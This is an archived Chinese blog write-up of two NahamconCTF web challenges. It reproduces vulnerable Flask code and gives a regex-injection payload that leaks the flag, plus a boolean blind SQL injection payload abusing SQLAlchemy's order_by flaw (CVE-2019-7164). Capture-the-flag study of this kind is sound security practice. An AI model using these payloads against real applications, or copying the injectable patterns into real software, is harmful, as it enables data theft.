---
title: 【NahamconCTF】 Personnel and Flaskmetal Alchemist
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2022/04/%E3%80%90nahamconctf%E3%80%91-personnel-and-flaskmetal-alchemist
published_at: '2022-04-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CVE
- Python
- SQLI
- Web
- 绕过
summary: '这是两道题目的WP合集，由于我只打了这两道题，所以就不分开写了（丢人） Personnel app.py #!…'
license: 版权归原作者所有
content_hash: sha256:558b7c0d61374efecfab59c6e738de930d93cfd3fb02f205824b7d407142b4e6
---

> **原文标题**：【NahamconCTF】 Personnel and Flaskmetal Alchemist
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2022/04/%E3%80%90nahamconctf%E3%80%91-personnel-and-flaskmetal-alchemist>
> **发布日期**：2022-04-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这是两道题目的WP合集，由于我只打了这两道题，所以就不分开写了（丢人）

![file](./images/01.webp)

### Personnel

app.py

```python
#!/usr/bin/env python
from flask import Flask, Response, abort, request, render_template
import random
from string import *
import re
app = Flask(__name__)
flag = open("flag.txt").read()
users = open("users.txt").read()
users += flag
@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "GET":
        return render_template("lookup.html")
    if request.method == "POST":
        name = request.form["name"]
        setting = int(request.form["setting"])
        if name:
            if name[0].isupper():
                name = name[1:]
        results = re.findall(r"[A-Z][a-z]*?" + name + r"[a-z]*?\n", users, setting)
        results = [x.strip() for x in results if x or len(x) > 1]
        return render_template("lookup.html", passed_results=True, results=results)
if __name__ == "__main__":
    app.run()
```

users.txt

```txt
miku
viewofthai
```

flag.txt

```txt
flag{xxxxxxxxxx}
```

审计下代码，只有一个注入点，`name = request.form["name"]`
于是运用[Regex101](https://regex101.com/)构造正则表达式

```
\nflag{[^\s]*?[\}\
```

就出了（正则表达式的熟练运用题）

### Flaskmetal Alchemist

这一题代码过长我就不放了，也许我会放个压缩包
[题目压缩包fma.zip](/wp-content/uploads/2022/04/fma.zip)
app.py

```python
from sqlalchemy import text
····
            metals = Metal.query.filter(
                Metal.name.like("%{}%".format(search))
            ).order_by(text(order))
····
```

主要有用的就这一些，sqlalchemy出现过order_by漏洞
[CVE-2019-7164](https://security.snyk.io/vuln/SNYK-SLES150-PYTHONSQLALCHEMYDOC-2737994)
[Sqlalchemy-Github-issues](https://github.com/sqlalchemy/sqlalchemy/issues/4481)
有什么好说的，直接开注！
在测试中，无法报错注入，于是只能bool盲注

![file](./images/02.webp)

exp

```ptython
from flask import Flask, render_template, request, url_for, redirect
from models import Metal
from database import db_session, init_db
from seed import seed_db
from sqlalchemy import text
seed_db()
search = "Lu"
order = f" case when 1=1 then 0 else randomblob(100000000000000) end "
metals = Metal.query.filter(Metal.name.like("% {}%".format(search))).order_by(text(order))
print(metals)
for item in metals:
    print(item.name)
```

然后爆就完了（不想自己写，抢miku的wp来用了~）

![file](./images/03.webp)
